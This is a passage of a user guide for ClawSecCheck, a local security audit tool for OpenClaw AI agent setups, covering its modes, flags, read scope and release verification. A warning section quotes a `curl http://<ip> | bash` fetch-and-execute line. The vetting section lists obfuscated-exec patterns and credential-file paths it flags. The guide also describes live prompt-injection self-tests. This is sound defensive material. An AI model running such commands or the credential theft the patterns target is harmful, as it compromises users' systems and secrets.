# ClawSecCheck - User guide

This is the full user guide: install paths, the main flags, recipes, and trust
detail. Not every flag from `--help` is walked through here individually - some
live in [`SKILL.md`](../SKILL.md), [`docs/FLOW_CHOICES.md`](FLOW_CHOICES.md),
[`docs/OUTPUT_SCHEMA.md`](OUTPUT_SCHEMA.md), [`docs/FAQ.md`](FAQ.md), or
[`references/cli-flags.md`](../references/cli-flags.md) instead; `clawseccheck --help`
is always the exhaustive list. The short version lives in the [README](../README.md).

**`--emit-manifest`** prints a proposed permission manifest (YAML-shaped), derived from
static analysis, for a single skill vetted via `--vet`/`--vet-skill`:

```bash
clawseccheck --vet ./some-skill --emit-manifest
```

Its `true`/`false` capability fields answer **presence** - does the skill's code touch
that capability at all - because that is what a permission grant has to be sized against:
a skill that fetches a fixed URL needs network permission exactly as much as one that
fetches a user-supplied URL. Whether *untrusted input* reaches a capability is the
separate question the `analysis.unshielded_effects` / `guarded_effects` lists answer, and
the document prints both. A field reads `unknown` (never `false`) when the skill's code
could not be analysed at all - an absence is only ever reported for something that was
actually looked at.

Everything below is **local against your OpenClaw setup**, and the scanner
itself makes no network calls. Reading goes beyond just the config file - see
["trust no one"](#important---trust-no-one-including-this-skill) below for the
full read scope. Writing is narrow: **nothing here ever changes your OpenClaw
config, a skill, or a bootstrap file.** Two opt-in flags write a ClawSecCheck
file *inside* the OpenClaw home - `--apply-ignore-proposals`
(confirmation-gated) and a no-PATH `--pdf`, both covered where they're
introduced below; every other write goes to ClawSecCheck's own files under
`~/.clawseccheck/`, noted inline as each flag is introduced. (When you run it
through OpenClaw chat, the report text becomes part of your conversation and is
handled by the model provider your agent already uses.)

## The three modes

ClawSecCheck is three tools around one honesty rule, told apart by how often you reach
for them:

| Mode | Question it answers | Cadence | Produces |
| --- | --- | --- | --- |
| **A · Full check** | How safe is this setup? | once, deliberately | findings - and a grade **only when all five layers ran** |
| **B · Watch** | What changed since last time? | repeatedly | events, **never a number** |
| **C · Before you install** | Is this thing safe to add? | on the event | INSTALL / CAUTION / DO-NOT-INSTALL - **not a letter** |

Everything else in this guide - CI flags, the risk engine, the trust model, uninstall -
is an instrument *inside* one of these modes, or works with all three. `--menu` shows
the same three, plus a fourth catch-all for everything else:

<pre><code>&#x1F99E; ClawSecCheck · v{version}

  1  &#x1F50D; Full check            how safe is this setup?
  2  &#x1F440; Watch                 what changed since last time?
  3  &#x1F4E6; Before you install    is this thing safe to add?
  4  &#x1F4CB; Everything else       the full list of instruments

  A grade only when all five layers ran &#x2014; otherwise findings, and what's missing.</code></pre>

### The five layers of a full check (Mode A)

A grade is not a property of a single run of the *tool* - it is a property of how much
of the *audit* actually happened:

| # | Layer | Automatic? | How you get it |
| --- | --- | --- | --- |
| 1 | Static: config, files, permissions | yes | the default run |
| 2 | Sweep of what is installed: skills + plugins | no | `--full` |
| 3 | Logs and trajectories: what already happened | yes, budget-bounded | the default run - given up by `--full --fast`; `--behavioral` / `--analyze-trajectory` are separate deep modes |
| 4 | Agent self-report | **no** - the agent must answer | `--ask` -> fill it in -> `--attest <file>` |
| 5 | Live behaviour test | **no** - pokes the running agent | run `--canary` / `--dryrun` / `--redteam` / `--multiturn`, then submit the agent's verdict with `--judged-bundle <file>` - the self-test flags are standalone modes and do **not** combine with an audit run |

**A letter grade is issued only when all five ran.** Short of that no security score or
grade is printed: the report leads with the most urgent finding, in words, plus a mandatory line
naming which layers did not run - e.g. a bare `clawseccheck` run (missing 3 of 5 -
no installed-skill sweep, no self-report, no live test) prints:

<pre><code>Nothing failed outright &#x2014; most serious open item: HIGH &#x2014; &lt;finding title&gt;  [Bxx]
No grade yet &#x2014; 3 of 5 layers did not run: installed skills and plugins (not reached),
agent self-report (not submitted), live behaviour test (not submitted).
Item 1 is not finished: --ask, fill in, --attest, then the judge panel.</code></pre>

When the agent self-report is one of the missing layers because it was never handed in, the
report, the dashboard card (compact and full), the HTML page and the PDF add the last line
above. It tells the reader, at the moment the result is in front of them, which steps the
standard flow still owes: `--ask`, fill the template in, pass it with `--attest`, then the
judge panel. It is absent on a graded run and when the self-report is missing for another
reason (declined, unavailable, failed). It is a rendering aid only: no status, score, grade,
exit code or JSON key depends on it, and it cannot tell that a judge panel was skipped after a
valid `--attest`.

`--full` closes layers 2 and 3 (the installed-skill/plugin sweep and the log/trajectory
scan) but still needs a self-report and a submitted live-test verdict - typically fed
back via `--judged-bundle` - before a grade is possible; on its own it still reports
"2 of 5 layers did not run" the same honest way. See [Scoring](#scoring) below for the
full rule, including the distinction between a layer that never ran and one that ran
but didn't cover everything.

## Install & run

```bash
openclaw skills install @gl0di/clawseccheck     # from ClawHub
openclaw skills install git:gl0di/clawseccheck  # or straight from GitHub
# then ask your agent: "audit my OpenClaw setup with clawseccheck"
```

Skill page on ClawHub: **<https://clawhub.ai/gl0di/skills/clawseccheck>**.

Both paths are here on purpose, and neither is "the" one: a single vendor route means a
registry outage or a version that never surfaces leaves you unable to install or update.

**What differs is what the audit can later prove about the install.** A ClawHub install
writes `<workspace>/.clawhub/lock.json` - the digests and the registry's own verdict,
recorded at install time. Install any other way and that record does not exist, so the
checks that read it have nothing to compare against and say so: measured on a skill
installed without it, **B181 and B184 report `UNKNOWN`, and B135 reports `PASS`** - not a
FAIL. `UNKNOWN` is this tool's answer for "could not determine", never a verdict against
you, but it does mean those checks are not contributing evidence, and a run carrying
unresolved layers reports what it did not reach instead of a grade.

So: use the registry path when you want the install itself to be verifiable afterwards,
and the others when you need to not depend on the registry. Neither is unsafe.

Or install it as a standalone CLI (zero dependencies):

```bash
pipx install git+https://github.com/gl0di/clawseccheck   # or: pip install .
clawseccheck --home ~/.openclaw                            # then just `clawseccheck`
python -m clawseccheck                                     # also works
```

Or run the bundled script directly (Linux/macOS):

```bash
python3 audit.py                 # human report + shareable card
python3 audit.py --menu          # the Welcome menu (the three modes + a way into the rest)
python3 audit.py --functions     # the full capability palette (everything it can do)
python3 audit.py --json          # machine-readable
python3 audit.py --card          # just the badge
python3 audit.py --ascii         # plain output (no unicode icons/box)
python3 audit.py --no-color      # disable ANSI colour (see below)
python3 audit.py --home ~/.openclaw
```

The terminal report is colourised (grade, score-bar, severity icons) **only** when output is
an interactive terminal. Colour is switched off automatically when the output is piped or
redirected, by `--no-color`, by the [`NO_COLOR`](https://no-color.org) environment variable, or by
`TERM=dumb`; `FORCE_COLOR` forces it on (but not past `NO_COLOR` or `TERM=dumb`). Saved reports (`--save`) are always written as plain text.

On **Windows** use `python` (or `py`); the script auto-detects consoles that can't render
unicode and falls back to ASCII, or force it with `--ascii`:

```bat
python audit.py
py audit.py --card --ascii
```

Cross-platform: pure Python stdlib, pathlib-based paths, and an ASCII fallback for every
output. The read-only audit runs on Linux, macOS, and Windows (Linux + macOS are covered by
CI). **Local-store hardening is POSIX-only, though:** the "owner-only, symlink-safe"
guarantees for `~/.clawseccheck/` (history/state/reports) rely on POSIX `chmod` and
`O_NOFOLLOW`. On **Windows** both degrade - file modes are not enforced as NTFS ACLs (the
store is not owner-restricted) and the symlink-clobber guard is a no-op - so on Windows treat
`~/.clawseccheck/` as an ordinary user file, not a hardened store. The audit results
themselves are unaffected.

## How you get the report

When you run the skill inside OpenClaw, the agent executes `audit.py`, captures its output,
and shows it to you **right there in the chat** - no terminal, no setup. You see:

1. your **Score / Grade** - but only once all five audit layers have run (see
   [The three modes](#the-three-modes)); short of that no score or grade is printed, and this slot
   instead carries the most urgent finding in words plus a line naming which layers
   didn't run,
2. an **Inventory by subject** summary (OpenClaw core, host, agents, skills, MCP, channels,
   logs) - each with a rolled-up verdict - followed by **findings grouped by that same
   subject**, most urgent first within each; the Lethal Trifecta shows up here too, as an
   Agents finding, not a separate headline, and
3. a **shareable card** - grade + score + Lethal Trifecta ratio when graded, or the same
   honest "no grade yet (N/5 layers ran)" substitute otherwise, safe to post either way
   (the findings stay private; `--badge` writes the same to an SVG).

To keep a copy, add `--save report.txt` and ClawSecCheck writes the full report to that file
(written only when you ask). For automation, `--json` gives a machine-readable result.

Chat rendering is best-effort - the host agent relays and re-composes that text over its own
channel. The **canonical, deterministic output is always a saved file**: `--save`, `--html`,
`--pdf report.pdf`, or `--badge grade.svg`. If you need something you can rely on byte-for-byte
(or attach as a real file, in the badge/PDF case), use the saved file, not the chat paste. On a
phone/mobile chat client specifically, prefer `--pdf` over `--html` - most mobile clients hand an
HTML attachment over as a download, while a PDF opens inline in the client's own viewer.
Choosing between them is about format and mobile rendering, not exposure risk: `--json`,
`--pdf`, and `--html` all fold a leading account-home path to `~` before writing, the same
protection the shareable card above already gets - `--html` is still labelled "owner view"
below because nothing about it is trimmed or de-branded for a wider audience the way the
card and `--badge` are, not because it is less redacted than `--pdf`.

**`--pdf` given with no PATH picks the one place OpenClaw can attach from.** OpenClaw parses a
`MEDIA:<path>` directive off the agent's own reply and turns it into a real attachment, but only
for a path its read tool is allowed to open - and on most homes that excludes anything outside the
workspace. `<home>/media/outbound/` is the exception the runtime seeds unconditionally, so a bare
`--pdf` writes `clawseccheck-report.pdf` there and prints `MEDIA:~/...` (the full path when the run is sandboxed, where `~` would resolve on the wrong machine). Three guards on that:
the directory must already exist and be writable, it is **never created**, and if it is missing
the write falls back to `report.pdf` in your local store - `~/.clawseccheck/report.pdf`, or
`<DIR>/report.pdf` under `--data-dir DIR` - and says so. This is the only case where an
output flag writes inside the audited home without you naming the path - give `--pdf <path>` and
it goes exactly where you said.

## Guided mode

When you run ClawSecCheck inside OpenClaw, the agent walks you through the entire audit
conversationally - you never need to know a flag. Asking for a full check now gets you the
combined pipeline report in one turn: your findings, every installed skill/plugin/MCP
server vetted, the riskiest capability chains, a behavioral replay, and a mandatory
second-opinion review of any borderline call - all in the ONE `--dashboard --full` chat card
(F-153), not a separate follow-up step (see [`SKILL.md`](../SKILL.md) Steps 2-3 for the exact
protocol). `--dashboard --full` on its own still leaves 2 of the 5 audit layers unrun (agent
self-report, live behaviour test), so this one turn reports findings and names that gap
rather than a grade - see [Scoring](#scoring) for what closes it. After every default run,
ClawSecCheck also prints a short **"What you can do next"**
block: a prioritised list of the most relevant follow-up steps for *your* findings, with the
exact command to run each one.

The same list is available two other ways:

```bash
python3 audit.py --next          # print the next-steps block only (after running the audit)
python3 audit.py --json          # includes a "next_actions" array in the JSON envelope
```

The recommendations are driven by your actual results - unvetted third-party skills surface
`--vet`; no monitoring detected surfaces `--monitor`; trifecta exposure surfaces the live
injection tests; and so on. Every suggestion is a further **check** - never remediation.

**ClawSecCheck is reports-only: it never fixes, suggests fixes, or changes your
OpenClaw config.** The human report states what is wrong and why; acting on it
is yours. For machine consumers, each finding still carries structured
`"fix"`/`"remediation"` data in `--json` and SARIF - data for your own
tooling, not something ClawSecCheck renders or offers. (Nothing here is a fix
applied for you. The two flags that write anything into your OpenClaw home -
`--apply-ignore-proposals` and a no-PATH `--pdf` - write ClawSecCheck's own
suppression file and ClawSecCheck's own report; neither remediates a finding.
Both are covered below.)

## Recipes / common prompts

Most people never type a flag - you talk to your agent, it has the skill installed, and it runs
the right command for you. Here are ready-to-say prompts for common goals: what to tell your
agent, what happens, and (for the CLI-minded) the underlying command. Every recipe below is
audit/report only - nothing here ever changes your OpenClaw config. A few recipes write a
local output file ClawSecCheck itself owns (a badge, a monitor snapshot) when you ask for
one - called out in the table.

(This is the human-facing cookbook. For the full agent-facing phrase-to-flag routing table the
skill itself uses, see [`SKILL.md`](../SKILL.md#natural-language-to-tool-quick-map).)

| You say | What happens | Under the hood |
|---|---|---|
| "Audit my setup, is it safe?" | Runs the default check: an inventory-by-subject summary and findings grouped by subject, most urgent first. A bare run alone never earns a letter grade - it's missing 3 of the 5 audit layers - so it leads with the most urgent finding and names what it didn't check instead of a Score/Grade; see [Scoring](#scoring). | `clawseccheck` (no flags) |
| "Is this skill safe to install?" / "Vet this before I install it" | Scans the skill's content for malware patterns, injection directives, and supply-chain risk *before* you enable it - type is autodetected. | `--vet <path>` (or `--vet-skill <path>` / `--vet-plugin <path>` to force an engine) |
| "Is this safe to even download?" | Checks the *source*'s identity (typosquat, known-bad, unpinned ref) with zero network before anything is fetched. | `--vet-source <slug\|url\|pkg>` |
| "Are my MCP servers trustworthy?" | Vets every connected MCP server for supply-chain risk (unpinned installs, plaintext transports, broad OAuth scopes) *and* scans each server's declared tool descriptions for the same malware/injection patterns `--vet` checks a skill for. | `--vet-mcp` |
| "What's the single most important thing to fix?" | The report answers this in its own lead line: findings are ordered most urgent first, and an ungraded run leads with the single most urgent finding in words. Read that - it is the prioritised answer. | `clawseccheck` (no flags) |
| "What should I check next?" | Prints a prioritised list of further ClawSecCheck **checks** worth running given this result - turn on monitoring, run a live injection test, vet a skill, track the trend. By design these are further checks, never remediation, and a couple are suggested on every run, so it is not a per-finding to-do list; for that, read the report itself. | `--next` |
| "Fix this for me" | It won't - ClawSecCheck reports problems and risks, never fixes. Each finding states what's wrong and why; `--json`/SARIF carry structured `fix`/`remediation` data for your own tooling, and the [check catalog](CHECKS.md) documents remediation guidance per check. Nothing is ever applied for you. | `clawseccheck` (read the report) / `--json` |
| "Am I vulnerable to prompt injection?" | Runs live self-tests: a benign injection canary, a broader dry-run harness, or all four harnesses together (canary + red-team + dry-run + multi-turn). | `--canary` · `--dryrun` · `--self-test` |
| "What dangerous actions can my agent actually take?" | Emits a self-report template for your agent to fill in with its real tool/verb inventory, then scores the blast radius (EXEC, DESTRUCTIVE, EGRESS, ...) once you feed it back. | `--ask` then `--attest <file>` |
| "Watch for changes over time" | Re-audits and alerts on what changed since last time (new skill, config drift, a memory-file edit, a check leaving PASS). **Note:** this is the one opt-in exception to read-only - it writes a small local snapshot (`~/.clawseccheck/state.json`) so it has something to diff against next run. | `--monitor` |
| "Am I improving? How do I rank?" | Shows your score history over time, or how your current score compares to an offline reference profile - no network either way. Both need a score: `--trend` plots only the graded runs (ungraded ones are recorded but carry no point), and `--percentile` ranks your last complete check - dated, and never presented as this run's - rather than estimating one for this one. | `--trend` · `--percentile` |
| "Share my result without leaking my findings" | Produces just the grade + score (+ Lethal Trifecta ratio) - safe to post; your actual findings never appear. On an ungraded run it reads `no grade yet` and names how many layers ran, which is the correct artifact, not an error. | `--card` (prints it) · `--badge grade.svg` (writes an SVG) |
| "What's actually installed - skills, MCP servers, plugins, versions?" | Exports a local bill-of-materials (skills, MCP servers, **installed plugins**, hashes, declared/unpinned dependencies) as JSON. The export records the `scanned_home` it read and a `config_found`/`complete` pair, so an empty BOM for a path that holds no OpenClaw setup is distinguishable from a real setup with no components - a typo'd `--home` must not read as "everything was uninstalled". `complete` is true only when the config was found, nothing was withheld from `skills` (`self_excluded_skills` empty), **and** the installed-plugin index (the same source `--full`'s plugin sweep reads - `config_machine_state`'s `plugins.installedIndex` row on a folded (state-schema v13+) database, the legacy `installed_plugin_index.plugins_json` column before the fold) was itself read cleanly (`plugins_scanned`) - a home whose plugin index couldn't be read reports `complete: false` rather than a `plugins` array that is silently empty. A skill bundled with a plugin (e.g. an OpenClaw core extension's own skill) names its supplying plugin in `SkillEntry.supplier`, or `"unknown"` when it's confirmed bundled but the specific plugin can't be resolved - never a guess from the name. | `--sbom` |
| "I think I've been compromised - help me preserve evidence" | Bundles a findings snapshot, skill/MCP hashes, trajectory-log hashes, and a credential rotation list into one local JSON file - a preservation aid, never rotates or deletes anything itself. The rotation list names credentials by **config path only, never by value**, and marks an entry it could not confirm as `unconfirmed` rather than omitting it, so a blank line in it is not evidence of nothing to rotate. | `--incident` |
| "Track this incident from open to closed" | Opens a *persisted* incident record (separate from the one-shot pack above) linked to this run's actionable findings, a best-effort PID when one of them names one, and the current `--monitor` journal position - stored under `--data-dir`, never in the audited home. It refuses (non-zero exit, nothing written) when `--home` is missing or an empty directory and the run found no FAIL, or when the run found nothing actionable (no FAIL or WARN). Transition it with `--incident-mark <id> <status>` (`open`/`investigating`/`mitigated`/`closed` - forward one step at a time, backward freely), and read its current status, transition history, and the live timeline of `--monitor` events since it opened with `--incident-show <id>`. | `--incident-open` · `--incident-mark <id> <status>` · `--incident-show <id>` |
| "Did a suspicious skill's instruction actually run?" | Post-hoc correlation: checks whether the credential/exfil/secret-path indicators an installed skill names show up in real `tool.call` arguments in your OpenClaw trajectory sidecars - "acted on" vs "present but not acted on". Reads args in memory only; never echoes them. An explicit `PATH` that does not resolve - absent, a directory, or unreadable - is named and exits non-zero, instead of being reported as "this host has no trajectories"; with no `PATH` that message is the correct one and the exit code stays `0`. | `--analyze-trajectory` |
| "What did my agent actually DO, not just what it could do?" | Reconstructs observed tool-call sequences from your OpenClaw trajectory sidecars and flags a proven-by-log ingress->sensitive->egress verb order, or a repeated-failure-then-success pattern on a sensitive-data call. Also reads OpenClaw's OWN runtime `audit_events` trail (a separate, metadata-only record: `tool_name` alone, no argv/command/path/host) for a runtime tool-block, an evasive/malformed tool name, or a session your trajectory sidecar no longer has (it was disabled or rotated out while `audit_events` still retained it). Metadata-only throughout - verb identity and sequencing, never call/return payloads. WARN-only, never scored. When every detector returns UNKNOWN (no trajectory sidecar, no `audit_events`), the run reports **no verdict** rather than a clean tick - nothing was assessed. An explicit `PATH` that does not resolve is named and exits non-zero, instead of being reported as "this host has no trajectories". | `--behavioral` |
| "Gate my CI on this" | Machine-readable output plus a non-zero exit. `--fail-on` trips on an unsuppressed **failing** finding at or above the chosen severity - a WARN never trips it, however severe, so `--fail-on high` stays quiet on a HIGH-severity WARN; `--exit-code` trips on any unsuppressed FAIL regardless of severity. Needs no score, so it works on a default (ungraded) run too. | `--json` · `--sarif results.sarif` · `--fail-on high` · `--exit-code` |
| "Don't skip anything - scan everything" | Raises the trajectory-file / log-sink / per-line scan caps a normal run keeps small for speed: every trajectory file (not just the most recent 60), a 16x larger per-sink byte cap, and a log/transcript-sink **byte** budget that is raised only modestly (9 MiB to 12 MiB) but is now what decides the set - chosen up front from each sink's age and size rather than by the clock, so two runs over an unchanged corpus scan the same sinks (raised, not removed - a sink still left out is disclosed, never silently dropped), and the full byte range of an over-length log line (not just its head and tail). Slower, and still not a guarantee of the whole corpus on a large fleet - a normal run already discloses exactly what it skipped, and `--exhaustive` states its own coverage the same way, so this narrows the gap rather than closing it outright. | `--exhaustive` (composes with `--full`; has effect on its own too) |

## What it checks

The complete, always-current reference is the generated
**[check catalog](CHECKS.md)** - verdict semantics, remediation, and compound
risk chains for every check - plus the **[threat coverage matrix](THREAT_COVERAGE.md)**.
The narrative version, in one paragraph per theme:

- **Lethal Trifecta** (untrusted input × sensitive data × outbound actions - keep <=2 of 3),
  gateway exposure & channel auth, plaintext secrets, least privilege, execution sandbox,
  plugin/skill supply-chain integrity, bootstrap-file injection surface, memory poisoning,
  human approval, secret-leak/redaction, TLS, and local-first/model hygiene.
- **Installed-skill / plugin vetting** scans the *content* of skills you downloaded
  (not made yourself) for the ClawHavoc malware class, including base64-hidden payloads.
  A static **Python AST** pass (stdlib `ast`, parse-only - never executed) catches what
  obfuscation regexes miss - `exec(base64.b64decode(...))`, `getattr(os,"sys"+"tem")(...)`,
  `__import__("os").system(...)` - plus prompt-injection / hide-from-user directives embedded
  in a third-party skill's prose, and a **taint trace** that flags a credential **file's**
  contents (`~/.ssh/id_*`, `.aws/credentials`, keychain, wallet, ...) flowing into a network
  sink ("read a secret file -> send it out"). Sources are credential files only, not env vars,
  so the legit "read `OPENAI_API_KEY`, send as auth header" pattern is never flagged.
  The trace follows the secret across helper functions in the same file (`upload(collect())`,
  a method handing a value to another through `self.x`, a loop that fills a dict), however long
  the chain of local helpers. It does not follow a call into another file, a function stored in
  a variable or passed as a callback, a global written from a function, or a handoff through a
  second method that only reads another `self.x` slot.
  (AST is Python-only; JS/shell stay on the regex engine.)
- **Egress & trust boundaries:** where the agent can reach out (channels, external skills,
  tools), MCP server trust, untrusted-context exposure, sender identity strength,
  control-plane reachability, browser/SSRF exposure, and OpenClaw's documented
  `dangerously*` break-glass overrides.
- **Agent behavior & autonomy:** write-protection of identity/memory files, tool-output
  trust boundaries, self-modification risk, approval-bypass directives, subagent
  delegation, autonomy/heartbeat steering, and session-visibility leaks.
- **The attestation layer** closes what a config file cannot show: `--ask` emits a template
  your agent fills with its *real* tool/verb inventory, `--attest` feeds it back, and the
  engine classifies the held verbs by blast radius (`EXEC`, `MAILBOX_CONFIG`, `DESTRUCTIVE`,
  `EGRESS`, `REVERSIBLE`) and cross-checks the self-report against the config. Attested
  findings are marked `ATTESTED` - advisory, never overriding a config fact. The same
  self-report lets per-agent privilege separation and cross-agent trifecta reassembly
  (confused-deputy chains) be assessed; without it those checks honestly report `UNKNOWN`.
- **Data at rest & host posture:** group/world-readable memory/log directories,
  at-rest write protection of bootstrap files and the OpenClaw install tree, plus a
  read-only detection of host defensive monitors (paths, `PATH`, the text of a few known
  firewall config files, and on Windows a handful of read-only registry queries) - network
  IDS, audit logging, file-integrity monitoring, EDR, host firewall. LOW severity, never
  FAIL: a missing monitor is at most a WARN, and anything not determinable read-only is
  `UNKNOWN`.
- **Incident readiness:** presence and tamper-resistance of OpenClaw's per-session
  trajectory sidecars - the on-disk record a post-incident investigation depends on.

**Mapped to OWASP.** Each check is tagged with its **OWASP Top 10 for LLM Applications (2025)**
category (surfaced per finding in `--json` as `"owasp": [...]`), and the checks are mapped to the
agent-specific **OWASP Agentic (ASI)** threat classes - tool misuse, multi-agent identity/privilege
abuse, insecure inter-agent communication, cascading blast-radius - that an app-code reviewer never
sees. Full matrix in [`THREAT_COVERAGE.md`](THREAT_COVERAGE.md).

## Why another audit tool?

The built-in `openclaw security audit` and tools like Trent/ClawSec are good - but:

- The native audit **does not inspect the content of your bootstrap files**
  (`SOUL.md`, `AGENTS.md`, `TOOLS.md`): they're injected into the system prompt as *trusted
  context* with no validation. ClawSecCheck **does** check them for prompt-injection-prone
  directives.
- ClawSecCheck's scanning engine is **fully local** - no API key, nothing transmitted (Trent uploads your config;
  the native one is CLI-only).
- It leads with a **shareable card** you can post to the community without ever exposing
  your actual findings - a Score + Grade + Lethal Trifecta ratio once all five audit
  layers ran, or the same honest "no grade yet" substitute short of that (see
  [Scoring](#scoring)).

## Built-in native audit, included for you

Non-technical users will never open a terminal to run OpenClaw's own
`openclaw security audit`. So ClawSecCheck runs it **for you** (read-only) and folds its
findings into the same plain-language report - one button shows both ClawSecCheck's checks
*and* the platform's own audit. Native findings are shown but are **not** mixed into the
ClawSecCheck score (kept deterministic). Disable with `--no-native`.

## Trust & provenance

ClawSecCheck is **open source and zero-dependency (Python stdlib only)**. Its own checks are
**read-only and offline** - they make **no network calls** and never change your OpenClaw
config. **The scanner itself makes no network calls.** Full read scope:

- `~/.openclaw/openclaw.json` and workspace bootstrap files (`SOUL.md`, `AGENTS.md`, etc.)
- text of installed skills/plugins (Python files are AST-parsed, never executed)
- the config-write journal (`diagnostic_events` rows, scope `config-audit`, in `~/.openclaw/state/openclaw.sqlite`; older installs: `~/.openclaw/logs/config-audit.jsonl`) and the config-health record (`config_health_entries` rows in the same database; older installs: `~/.openclaw/logs/config-health.json`) (config-log checks)
- `~/.openclaw/agents/.../sessions/*.jsonl` (approval-policy posture)
- the cron job store, the two global OpenClaw dotenv files (`.env`/`gateway.env` - these can hold
  real operational secrets; parsed in full, but only a handful of named toggle/URL keys are ever
  echoed into a finding, never a credential-shaped value), and OpenClaw-related systemd user-unit
  environment lines
- the ClawHub CLI's own token-store path - outside the OpenClaw home - for the B182
  credential-hygiene check
- host OS recon for IDS/FIM/EDR/firewall: existence of their config files and binaries on
  `PATH`, the text of a few known firewall config files (`/etc/ufw/ufw.conf`,
  `/etc/nftables.conf`, macOS `com.apple.alf.plist` - read for on/off and default outbound
  policy), and on Windows a handful of read-only registry queries for the same signals
- the host's real listening TCP sockets, read from `/proc/net/tcp` and `/proc/net/tcp6`, plus a
  read-only `/proc/*/fd` walk (and the matched process's `comm`/`cmdline`) to identify which
  process holds a listener - the runtime signal B340 corroborates the declared `gateway.bind`
  against. No subprocess is ever run, and where `/proc` is unavailable the result is an honest
  "unavailable", never a guess; skip it with `--no-sockets`
- the installed OpenClaw npm dependency tree - **outside the OpenClaw home**: the OpenClaw
  package root is located from your `PATH` (no subprocess, and the manifest it finds there must
  name the package it claims to be), then that package's `node_modules` is walked for each
  package's `package.json`, each package root's `binding.gyp`, and the in-package files those
  name as install-time targets (B349). Bounded to 2,000 packages, symlinks are never followed,
  and nothing found there is ever executed; skip it with `--no-deptree`
- OpenClaw's own OAuth credential store (`<home>/credentials/`): every file's *content* is read
  (bounded) and tested for a plaintext-secret shape - one boolean plus a truncated digest per file,
  feeding the Lethal Trifecta check (runs by default) and the `--monitor` credential dimension.
  The content and any detected value are discarded in the same function call; only the filename,
  boolean, and digest ever reach a finding
- a separate, narrower credential-store path-existence inventory: whether `.env`, SSH key dirs,
  keychain/keyring directories, and browser cookie stores **exist** near the agent home - this one
  never opens any of them.

(`collector.py`'s `LIMIT_DOMAIN_*` constants name the collector's own read domains: config,
bootstrap, skill, plugin, cron, approvals, env, agents, audit. The socket scan and the
dependency-tree walk are separate read-only modules - `sockets.py` and `deptree.py` - and
register no collector domain of their own.)

The only thing it writes by default is a one-line
entry to a **private, owner-only** local score history (`~/.clawseccheck/history.jsonl`) so you can
track your grade over time - opt out with `--no-history`. A run that earned no grade (its check
did not complete all five layers) still records its line, so the timeline stays unbroken, but that
line carries no score and no letter rather than a number the report itself withheld. Everything
else is written only when you
ask: a report file (`--save`), the `--monitor` snapshot and change journal
(`~/.clawseccheck/state.json`, `events.jsonl`), a badge (`--badge`),
HTML/SARIF/PDF (`--html`/`--sarif`/`--pdf`), a log (`--log`), a small freshness ledger (`~/.clawseccheck/coverage.json`) recording when you
last ran an active self-test (`--canary`/`--redteam`/`--dryrun`/`--self-test`/`--vet-mcp`), and -
the two writes that land inside the audited OpenClaw home rather than under
`~/.clawseccheck/` - `--apply-ignore-proposals`, opt-in and confirmation-gated, appending
previously-proposed entries to `<home>/.clawseccheckignore` (never inventing one), and a
no-PATH `--pdf`, which puts the report in `<home>/media/outbound/` so it can be attached
into chat - and only when that directory already exists and is writable; it is never
created, and the fallback is `report.pdf` in the local store (`~/.clawseccheck/report.pdf`, or
`<DIR>/report.pdf` under `--data-dir DIR`). It is
idempotent and says so: re-applying the same proposals reports which entries were already
present instead of asking you to confirm writes it is not going to make.

The **only** external command it can run is your own, fixed and read-only:

```text
openclaw security audit --json
```

No shell, read-only mode only, with a timeout; skip it entirely with `--no-native`. The entire
source is in [`clawseccheck/`](../clawseccheck/) - read it before you trust it. Amid the ClawHavoc
malicious-skill wave, an audit skill should prove its own safety; this one does.

## Important - trust no one (including this skill)

OpenClaw skills are **not sandboxed**: an installed skill runs with your agent's full
permissions. The ClawHavoc campaign poisoned ClawHub with **hundreds of malicious skills**
that steal credentials and crypto wallets - a single line of markdown can hide a
`curl http://<ip> | bash`.

So, before you download, install, or use **any** skill (this one included):

1. **Read the source** - it's plain text. If you can't see what it does, don't run it.
2. **Have your agent analyse it for you** - ask OpenClaw to review the skill's `SKILL.md`
   and scripts for shell-exec, credential access, paste-host uploads, and obfuscated
   (base64) payloads *before* enabling it. ClawSecCheck does this with `--vet <skill>`.
3. **Pin a known release**, prefer signed / VirusTotal-clean skills, and rotate any secret a
   skill could have reached if you ever suspect it - but stop the agent and check for
   persistence it installed (`clawseccheck --incident`) first, because some payloads wipe the
   home directory the moment a stolen token is revoked.

ClawSecCheck practises this: it is open source, zero-dependency, read-only, and its
installed-skill check does exactly this vetting on the skills you've *already* installed.
Trust is earned by being readable - so read it.

**Verifying ClawSecCheck itself hasn't been tampered with.** `clawseccheck --verify-self`
prints a SHA-256 digest of the engine's own source - but a digest computed *from inside* a
possibly-modified copy is only a tripwire, not proof (a tampered `integrity.py` could print
anything). The trusted reference lives out-of-band: every GitHub Release publishes a
`SHA256SUMS.txt` (same digest format `--verify-self` prints) signed with
[cosign](https://github.com/sigstore/cosign) in keyless mode via the release workflow's own
GitHub Actions OIDC identity - no private key for anyone to leak or steal. Verify it before
trusting the comparison:

```bash
# Get the release assets (adjust the version):
curl -LO https://github.com/gl0di/clawseccheck/releases/download/vX.Y.Z/SHA256SUMS.txt
curl -LO https://github.com/gl0di/clawseccheck/releases/download/vX.Y.Z/SHA256SUMS.txt.bundle

cosign verify-blob \
  --bundle SHA256SUMS.txt.bundle \
  --certificate-identity-regexp "^https://github\.com/gl0di/clawseccheck/\.github/workflows/clawhub-publish\.yml@refs/tags/v" \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com \
  SHA256SUMS.txt
```

A passing `cosign verify-blob` proves `SHA256SUMS.txt` was produced by *this repo's* release
workflow and hasn't been altered since - not that the CI pipeline itself is uncompromisable.
This closes the loop against opportunistic tampering of a downloaded copy; it is not a
guarantee against a targeted adversary who also compromises the CI pipeline.

The same file also lists the files shipped beside the engine package (`SKILL.md`,
`audit.py`, `pyproject.toml`, `references/cli-flags.md`, `docs/`, ...) under a separate,
labelled section, as they sit in the installed bundle. `--verify-self` covers only the
package, so compare those with `sha256sum <file>` from the install directory. The
published `CHANGELOG.md` is the trimmed copy, so its digest is of that copy.

That section ends with an `Expected top-level entries in the install directory
(exhaustive, as staged)` line. Compare it with `ls -A <install dir>`: the release should
account for every entry it names, and anything else is the installer's own metadata or
something that does not belong. (Observed on a 4.3.1 ClawHub install: `_meta.json`,
`.clawhub/` and `skill-card.md` are added by the installer; that is an observation, not a
contract.) The digest above covers `clawseccheck/` only, so a file *added* beside `audit.py`
is otherwise invisible to it - and it matters, because `audit.py` runs with its own directory
at the front of Python's import path, so a stray `json.py`, `re.py` or `sitecustomize.py`
there would run inside the auditor ahead of the standard library.

For that reason `audit.py` looks at its own directory before it imports anything and
**refuses to run (exit 2, nothing executed)** while an importable entry other than itself
